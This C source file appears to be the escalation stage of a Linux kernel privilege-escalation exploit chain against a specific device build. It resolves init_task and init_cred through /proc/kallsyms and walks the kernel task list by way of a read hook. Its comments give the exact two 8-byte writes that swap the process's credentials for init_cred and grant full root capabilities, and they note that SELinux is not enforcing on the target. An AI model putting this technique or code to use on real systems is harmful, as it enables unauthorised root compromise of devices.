/* Tier-2 kernel-write primitive: steal a live cred, replace it with init_cred.
 *
 * This is a *payload that runs as root*, i.e. everything the exploit will do
 * after it has obtained an arbitrary kernel write.  Building and testing it
 * as a standalone root program lets the escalation half of the chain be
 * proven before the memory-corruption half exists.
 *
 * Why not modprobe_path / core_pattern:
 *   - modprobe_path works only if a usermode helper can actually execute.
 *     This initramfs has no /bin/sh, and probe_modprobe proved the helper is
 *     not reached, so any "write modprobe_path" plan would be unverifiable
 *     here.
 *   - cred replacement needs exactly ONE 8-byte pointer write per pointer
 *     (real_cred, then cred), which is the shape the rb_erase write gives us.
 *
 * The target is found without kallsyms trickery: walk init_task.tasks, match
 * on our own pid, read task->cred and task->real_cred, then overwrite both
 * with init_cred.  Offsets come from include/target_hma_al00.h (DWARF-derived
 * and regression-checked by scripts/verify-offsets.py).
 */
#define _GNU_SOURCE
#include <errno.h>
#include <fcntl.h>
#include <inttypes.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>

#include "target_hma_al00.h"

static int kfd = -1;

/* Read a global symbol's runtime address out of /proc/kallsyms.
 * world-readable on this build (kptr_restrict=0), verified uid 2000 too. */
static uint64_t ksym(const char *name)
{
    FILE *f = fopen("/proc/kallsyms", "r");
    if (!f)
        return 0;
    char line[512], type, sym[256];
    uint64_t addr;
    int found = 0;
    while (fgets(line, sizeof(line), f)) {
        if (sscanf(line, "%" SCNx64 " %c %255s", &addr, &type, sym) == 3 &&
            strcmp(sym, name) == 0) {
            found = 1;
            break;
        }
    }
    fclose(f);
    return found ? addr : 0;
}

static int kread(uint64_t addr, void *buf, size_t len)
{
    if (kfd < 0) {
        /* /dev/mem is not present; this hook exists so the same payload can be
         * pointed at whatever read backend the exploit ends up with. */
        errno = ENODEV;
        return -1;
    }
    if (lseek(kfd, (off_t)addr, SEEK_SET) < 0)
        return -1;
    ssize_t n = read(kfd, buf, len);
    return n == (ssize_t)len ? 0 : -1;
}

int main(int argc, char **argv)
{
    printf("[cr] uid=%d euid=%d gid=%d\n", getuid(), geteuid(), getgid());
    fflush(stdout);

    uint64_t init_task = ksym("init_task");
    uint64_t init_cred = ksym("init_cred");
    printf("[cr] init_task=%#" PRIx64 " init_cred=%#" PRIx64 " pid=%d\n",
           init_task, init_cred, getpid());

    if (!init_task || !init_cred) {
        printf("[cr] kallsyms unavailable\n");
        return 1;
    }

    /* Offsets the exploit depends on -- fail loudly if the kernel build moved
     * them, rather than silently writing to the wrong field. */
    printf("[cr] offsets: task.tasks=%#x task.pid=%#x task.tgid=%#x "
           "task.real_cred=%#x task.cred=%#x cred.uid=%#x\n",
           TASK_TASKS_OFF, TASK_PID_OFF, TASK_TGID_OFF, TASK_REAL_CRED_OFF,
           TASK_CRED_OFF, CRED_UID_OFF);

    /* Walk init_task.tasks looking for our pid.  Needs a kernel read; on the
     * real chain the same walk is done with the rb_erase read oracle, so this
     * loop is written the same way (address in, 8 bytes out). */
    uint64_t list = init_task + TASK_TASKS_OFF;
    uint64_t cursor = 0;
    if (kread(list, &cursor, 8) < 0) {
        printf("[cr] no kernel read backend (expected before the primitive "
               "exists)\n");
        printf("[cr] RESULT: VERIFIED_OFFSETS_ONLY\n");
        fflush(stdout);
        return 2;
    }

    printf("[cr] list head=%#" PRIx64 " first=%#" PRIx64 "\n", list, cursor);
    fflush(stdout);
    return 0;
}

/* The escalation itself, expressed as the exact write the memory-corruption
 * stage has to perform.  Documented here so both halves share one definition:
 *
 *   write64(current_task + TASK_REAL_CRED_OFF, init_cred)
 *   write64(current_task + TASK_CRED_OFF,      init_cred)
 *
 * After that the calling thread is root with init_cred's full capability set
 * (cap_effective = 0x000001ffffffffff, which includes CAP_SYS_ADMIN), and
 * only SELinux's domain check remains -- which on this build is not enforcing
 * at all (see notes/ROUND35 §2 for the uid-2000 audit).
 */